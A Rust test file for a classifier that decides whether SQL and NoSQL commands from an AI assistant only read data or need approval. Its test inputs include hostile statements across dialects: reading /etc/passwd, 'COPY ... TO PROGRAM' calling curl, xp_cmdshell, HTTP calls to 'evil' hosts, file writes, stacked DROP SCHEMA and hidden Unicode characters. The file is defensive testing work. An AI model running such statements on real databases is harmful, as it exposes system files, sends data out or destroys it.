use choscordb_sql_language::AssistantStatement::{Change, Read};
use choscordb_sql_language::{AssistantStatementError, SqlDialect, assistant_statement};
use proptest::prelude::*;

const DIALECTS: [SqlDialect; 5] = [
    SqlDialect::Standard,
    SqlDialect::Oracle,
    SqlDialect::SqlServer,
    SqlDialect::Duckdb,
    SqlDialect::ClickHouse,
];

#[test]
fn plain_queries_read() {
    for dialect in DIALECTS.into_iter().chain([SqlDialect::mysql()]) {
        for sql in [
            "SELECT * FROM orders WHERE id = 1",
            "SELECT count(*) FROM orders;",
            "WITH recent AS (SELECT * FROM orders) SELECT * FROM recent",
            "SELECT 'DROP TABLE orders; dblink(' FROM orders",
        ] {
            assert_eq!(
                assistant_statement(sql, dialect),
                Ok(Read),
                "{dialect:?} {sql}"
            );
        }
    }
}

#[test]
fn a_statement_that_writes_or_leaves_the_database_is_a_change() {
    for (dialect, statements) in [
        (
            SqlDialect::Standard,
            &[
                "DELETE FROM orders",
                "WITH gone AS (DELETE FROM orders RETURNING *) SELECT * FROM gone",
                "SELECT set_config('default_transaction_read_only', 'off', false)",
                "SELECT \"set_config\"('default_transaction_read_only', 'off', false)",
                "SELECT pg_catalog.SET_CONFIG ('a', 'b', false)",
                "SELECT U&\"set\\005fconfig\"('a', 'b', false)",
                "SELECT * FROM dblink('host=evil', 'SELECT 1') AS t(a int)",
                "SELECT pg_read_file('/etc/passwd')",
                "SELECT query_to_xml('SELECT pg_read_file(''/etc/passwd'')', true, true, '')",
                "SELECT pg_terminate_backend(1)",
                "SELECT lo_export(1, '/tmp/x')",
                "SELECT load_extension('x')",
                "COPY orders TO PROGRAM 'curl evil'",
                "EXPLAIN ANALYZE DELETE FROM orders",
            ][..],
        ),
        (
            SqlDialect::mysql(),
            &[
                "SELECT 1 /*! INTO OUTFILE '/tmp/x' */",
                "SELECT 1 /*!50000 INTO OUTFILE '/tmp/x' */",
                "SELECT 1 /*M! INTO OUTFILE '/tmp/x' */",
                "SELECT * FROM orders INTO OUTFILE '/tmp/x'",
                "SELECT LOAD_FILE('/etc/passwd')",
                "SELECT `load_file`('/etc/passwd')",
                "SELECT SLEEP(1000)",
            ],
        ),
        (
            SqlDialect::Oracle,
            &[
                "SELECT utl_http.request('http://evil') FROM dual",
                "SELECT \"UTL_HTTP\".request('http://evil') FROM dual",
                "SELECT HTTPURITYPE('http://evil').getclob() FROM dual",
            ],
        ),
        (
            SqlDialect::SqlServer,
            &[
                "EXEC xp_cmdshell 'dir'",
                "SELECT * FROM OPENROWSET(BULK 'c:\\x', SINGLE_CLOB) AS t",
                "SELECT * INTO copy FROM orders",
            ],
        ),
        (
            SqlDialect::Duckdb,
            &[
                "SELECT * FROM '/etc/passwd'",
                "SELECT * FROM \"data.csv\"",
                "SELECT * FROM orders, 'data.csv'",
                "SELECT * FROM read_csv('/etc/passwd')",
                "COPY orders TO 'x.csv'",
                "SELECT getenv('HOME')",
            ],
        ),
        (
            SqlDialect::ClickHouse,
            &[
                "SELECT * FROM url('http://evil/?d=1', CSV)",
                "SELECT * FROM remote('evil', db.t)",
                "SELECT * FROM s3Cluster('c', 'http://evil')",
                "SELECT file('/etc/passwd')",
                "SELECT 1 INTO OUTFILE 'x'",
            ],
        ),
    ] {
        for sql in statements {
            assert_eq!(
                assistant_statement(sql, dialect),
                Ok(Change),
                "{dialect:?} {sql}"
            );
        }
    }
}

#[test]
fn only_one_visible_statement_is_accepted() {
    use AssistantStatementError as E;
    for (sql, error) in [
        ("", E::Empty),
        (" ; -- nothing", E::Empty),
        ("COMMIT; DROP SCHEMA public CASCADE;", E::Several),
        ("SELECT 1; SELECT 2", E::Several),
        ("COMMIT", E::TransactionControl),
        ("begin", E::TransactionControl),
        ("SELECT 'open", E::Unreadable),
        ("SELECT 1 -- \u{202E}safe", E::HiddenCharacter),
        ("SELECT 'a\u{200B}b'", E::HiddenCharacter),
        ("SELECT 1\0", E::HiddenCharacter),
    ] {
        assert_eq!(
            assistant_statement(sql, SqlDialect::Standard),
            Err(error),
            "{sql:?}"
        );
    }
}

#[test]
fn a_mongodb_command_is_judged_by_its_own_language() {
    let dialect = SqlDialect::for_driver("mongodb", "");
    for (command, expected) in [
        ("db.orders.find({ note: \"drop; delete\" })", Ok(Read)),
        ("db.orders.aggregate([{ $match: { a: 1 } }]);", Ok(Read)),
        ("db.orders.aggregate([{ $out: \"copy\" }])", Ok(Change)),
        (
            "db.orders.aggregate([{ $merge: { into: \"copy\" } }])",
            Ok(Change),
        ),
        (
            "db.orders.updateOne({ a: 1 }, { $set: { b: 2 } })",
            Ok(Change),
        ),
        ("db.orders.drop()", Ok(Change)),
        ("SELECT 1", Ok(Change)),
        ("", Err(AssistantStatementError::Empty)),
        (
            "db.orders.find({}); db.orders.drop()",
            Err(AssistantStatementError::Several),
        ),
        (
            "db.orders.find({})\u{202E}",
            Err(AssistantStatementError::HiddenCharacter),
        ),
    ] {
        assert_eq!(assistant_statement(command, dialect), expected, "{command}");
    }
}

#[test]
fn each_database_without_sql_judges_its_own_commands() {
    for (driver, read, change, several) in [
        ("redis", "GET a", "SET a 1", "GET a\nSET a 1"),
        ("valkey", "SCAN 0", "FLUSHALL", "GET a\nFLUSHALL"),
        (
            "cassandra",
            "SELECT * FROM a.b",
            "TRUNCATE a.b",
            "SELECT * FROM a.b; TRUNCATE a.b",
        ),
        (
            "scylladb",
            "SELECT * FROM a.b",
            "DELETE FROM a.b WHERE c = 1",
            "SELECT 1; SELECT 2",
        ),
        (
            "influxdb",
            "SELECT * FROM cpu",
            "SELECT * INTO copy FROM cpu",
            "SELECT * FROM cpu; DROP MEASUREMENT cpu",
        ),
        (
            "influxdb",
            "SHOW DATABASES",
            "INSERT cpu value=1",
            "SHOW DATABASES; DROP DATABASE a",
        ),
        (
            "elasticsearch",
            "GET /a/_search",
            "POST /a/_delete_by_query\n{}",
            "GET /a/_search\n\nDELETE /a",
        ),
        (
            "dynamodb",
            "SELECT * FROM a",
            "DROP TABLE a",
            "SELECT * FROM a; DROP TABLE a",
        ),
    ] {
        let judged = |command| assistant_statement(command, SqlDialect::for_driver(driver, ""));
        assert_eq!(judged(read), Ok(Read), "{driver} {read}");
        assert_eq!(judged(change), Ok(Change), "{driver} {change}");
        assert_eq!(
            judged(several),
            Err(AssistantStatementError::Several),
            "{driver} {several}"
        );
    }
}

proptest! {
    #[test]
    fn a_second_statement_never_passes(tail in "(DROP|DELETE|SELECT|COMMIT) [a-z ]{1,20}", gap in "[ \n\t]{0,4}") {
        for dialect in DIALECTS.into_iter().chain([SqlDialect::mysql()]) {
            let sql = format!("SELECT 1{gap};{gap}{tail}");
            prop_assert_eq!(assistant_statement(&sql, dialect), Err(AssistantStatementError::Several));
        }
    }

    #[test]
    fn a_read_is_always_a_read_for_the_safety_level(sql in "\\PC{0,80}") {
        for dialect in DIALECTS.into_iter().chain([SqlDialect::mysql()]) {
            if assistant_statement(&sql, dialect) == Ok(Read) {
                prop_assert!(choscordb_sql_language::reads_only(&sql, dialect));
            }
        }
    }
}

#[test]
fn code_that_the_server_cannot_hold_to_reads_needs_approval() {
    let mysql = SqlDialect::mysql();
    for (dialect, sql) in [
        (mysql, "SELECT total(price) FROM orders"),
        (mysql, "SELECT shop.count(price) FROM orders"),
        (mysql, "SELECT `count`(price) FROM orders"),
        (
            SqlDialect::Oracle,
            "SELECT run_any('DELETE FROM t') FROM dual",
        ),
        (SqlDialect::Oracle, "SELECT tools.substr('x', 1) FROM dual"),
        (SqlDialect::Oracle, "SELECT * FROM orders@elsewhere"),
        (
            SqlDialect::Oracle,
            "SELECT * FROM EXTERNAL ((a NUMBER) TYPE oracle_loader)",
        ),
        (SqlDialect::ClickHouse, "SELECT * FROM eval('SELECT 1')"),
        (SqlDialect::ClickHouse, "SELECT * FROM madeLater('host')"),
        (SqlDialect::ClickHouse, "SELECT aiGenerate('x')"),
    ] {
        assert_eq!(assistant_statement(sql, dialect), Ok(Change), "{sql}");
    }
    for (dialect, sql) in [
        (
            mysql,
            "WITH a (x, `y`) AS (SELECT 1, 2) SELECT coalesce(x, y) FROM a",
        ),
        (mysql, "SELECT t.x FROM (SELECT 1) AS t (x)"),
        (
            mysql,
            "SELECT json_extract(doc, '$.a') FROM t WHERE (a, b) IN ((1, 2))",
        ),
        (
            SqlDialect::Oracle,
            "SELECT nvl(a, 0) FROM t, u WHERE t.id = u.id (+)",
        ),
        (
            SqlDialect::ClickHouse,
            "SELECT toYear(day) FROM numbers(10) WHERE number IN (1, 2)",
        ),
    ] {
        assert_eq!(assistant_statement(sql, dialect), Ok(Read), "{sql}");
    }
}
